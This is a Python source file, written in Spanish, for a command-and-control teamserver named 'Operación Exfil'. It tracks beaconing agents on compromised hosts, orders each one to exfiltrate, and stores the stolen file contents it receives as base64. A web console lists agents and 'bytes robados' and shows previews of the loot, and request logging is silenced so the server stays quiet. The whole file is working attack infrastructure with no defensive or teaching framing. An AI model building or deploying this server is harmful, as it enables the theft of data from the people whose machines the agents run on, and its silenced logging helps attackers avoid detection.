#!/usr/bin/env python3
"""c2.py — teamserver + consola de operaciones (Operación Exfil)

Endpoints:
  POST /beacon  {"id": "user@host"}        → {"exfil": true/false}
  POST /exfil   {"id", "archivo", "datos"} → guarda el loot (datos = base64)
  GET  /        → consola web (auto-refresh 3s)
"""
import json
import base64
import os
from http.server import HTTPServer, BaseHTTPRequestHandler
from datetime import datetime

PUERTO = int(os.environ.get("PORT", 8443))

agentes = {}   # id -> {"ip", "primero", "ultimo", "beacons", "exfil"}
loot = []      # {"agente", "archivo", "tam", "hora", "preview"}


def ahora():
    return datetime.now().strftime("%H:%M:%S")


def consola():
    n_agentes = len(agentes)
    n_archivos = len(loot)
    n_bytes = sum(l["tam"] for l in loot)

    filas_agentes = "".join(
        f"<tr><td class='{'ok' if a['exfil'] else 'wait'}'>{'●'}</td>"
        f"<td>{id_}</td><td class='dim'>{a['ip']}</td>"
        f"<td class='dim'>{a['ultimo']}</td>"
        f"<td class='dim'>{a['beacons']}</td>"
        f"<td class='{'ok' if a['exfil'] else 'wait'}'>{'LOOT ✔' if a['exfil'] else 'esperando…'}</td></tr>"
        for id_, a in sorted(agentes.items(), key=lambda x: x[1]["primero"])
    ) or "<tr><td colspan='6' class='dim'>sin agentes todavía — esperando el primer beacon…</td></tr>"

    tarjetas_loot = "".join(
        f"<div class='loot'><div class='loot-head'><span class='alert'>▣ {l['archivo']}</span>"
        f"<span class='dim'>{l['agente']} · {l['hora']} · {l['tam']} B</span></div>"
        f"<pre>{l['preview']}</pre></div>"
        for l in reversed(loot[-8:])
    ) or "<div class='loot dim'>la bandeja está vacía — nadie ha exfiltrado nada… todavía</div>"

    return f"""<!doctype html><html><head><meta charset="utf-8">
<meta http-equiv="refresh" content="3"><title>EXFIL-OPS · teamserver</title>
<style>
  * {{ box-sizing: border-box; margin: 0; }}
  body {{ background:#0d1117; color:#e8f4f8; font:13px/1.5 'JetBrains Mono',monospace; padding:18px 26px; }}
  .top {{ display:flex; justify-content:space-between; align-items:center;
          border-bottom:1px solid #173038; padding-bottom:12px; margin-bottom:16px; }}
  .top h1 {{ font-size:17px; letter-spacing:2px; color:#00e5ff; }}
  .live {{ color:#ff2d78; animation:b 1.2s infinite; font-size:11px; letter-spacing:1px; }}
  @keyframes b {{ 50% {{ opacity:.25 }} }}
  .stats {{ display:flex; gap:14px; margin-bottom:18px; }}
  .stat {{ flex:1; background:#101820; border:1px solid #173038; border-radius:6px; padding:12px 16px; }}
  .stat b {{ display:block; font-size:26px; color:#00e5ff; }}
  .stat span {{ font-size:10px; letter-spacing:2px; color:#6e8a96; }}
  .grid {{ display:grid; grid-template-columns:1.1fr 1fr; gap:18px; }}
  h2 {{ font-size:11px; letter-spacing:2px; color:#6e8a96; margin-bottom:8px; }}
  table {{ width:100%; border-collapse:collapse; background:#101820; border:1px solid #173038; border-radius:6px; }}
  th {{ text-align:left; font-size:10px; letter-spacing:1px; color:#6e8a96;
       padding:8px 10px; border-bottom:1px solid #173038; }}
  td {{ padding:7px 10px; border-bottom:1px solid #12202a; }}
  .ok {{ color:#2ab95b; }} .wait {{ color:#ffb02d; }} .dim {{ color:#6e8a96; }}
  .alert {{ color:#ff2d78; }}
  .loot {{ background:#101820; border:1px solid #173038; border-radius:6px; padding:10px 12px; margin-bottom:10px; }}
  .loot-head {{ display:flex; justify-content:space-between; margin-bottom:6px; }}
  pre {{ color:#2ab95b; font-size:11px; white-space:pre-wrap; }}
</style></head><body>
<div class="top"><h1>EXFIL-OPS · TEAMSERVER</h1>
  <span class="live">● LIVE — {ahora()}</span></div>
<div class="stats">
  <div class="stat"><b>{n_agentes}</b><span>AGENTES</span></div>
  <div class="stat"><b>{n_archivos}</b><span>ARCHIVOS EXFILTRADOS</span></div>
  <div class="stat"><b>{n_bytes}</b><span>BYTES ROBADOS</span></div>
</div>
<div class="grid">
  <div><h2>// AGENTES</h2>
    <table><tr><th></th><th>AGENTE</th><th>IP</th><th>ÚLTIMO</th><th>BEACONS</th><th>ESTADO</th></tr>
    {filas_agentes}</table></div>
  <div><h2>// BANDEJA DE LOOT</h2>{tarjetas_loot}</div>
</div>
</body></html>"""


class C2(BaseHTTPRequestHandler):
    def _json(self):
        n = int(self.headers.get("Content-Length", 0))
        return json.loads(self.rfile.read(n) or b"{}")

    def _responde(self, datos, code=200, tipo="application/json"):
        cuerpo = datos if isinstance(datos, bytes) else json.dumps(datos).encode()
        self.send_response(code)
        self.send_header("Content-Type", tipo)
        self.end_headers()
        self.wfile.write(cuerpo)

    def do_GET(self):
        self._responde(consola().encode(), tipo="text/html; charset=utf-8")

    def do_POST(self):
        datos = self._json()
        if self.path == "/beacon":
            id_ = datos.get("id", "desconocido")
            a = agentes.setdefault(id_, {"ip": self.client_address[0],
                                         "primero": ahora(), "beacons": 0, "exfil": False})
            a.update(ultimo=ahora(), beacons=a["beacons"] + 1, ip=self.client_address[0])
            self._responde({"exfil": not a["exfil"]})
        elif self.path == "/exfil":
            crudo = base64.b64decode(datos.get("datos", ""))
            id_ = datos.get("id", "desconocido")
            loot.append({"agente": id_, "archivo": datos.get("archivo", "?"),
                         "tam": len(crudo), "hora": ahora(),
                         "preview": crudo[:300].decode(errors="replace")})
            if id_ in agentes:
                agentes[id_]["exfil"] = True
            print(f"[+] EXFIL de {id_}: {datos.get('archivo')} ({len(crudo)} B)")
            self._responde({"ok": True})
        else:
            self._responde({"error": "ruta desconocida"}, 404)

    def log_message(self, *args):
        pass  # un buen C2 no hace ruido


if __name__ == "__main__":
    print(f"[*] teamserver EXFIL-OPS en :{PUERTO} — consola en http://localhost:{PUERTO}")
    HTTPServer(("0.0.0.0", PUERTO), C2).serve_forever()
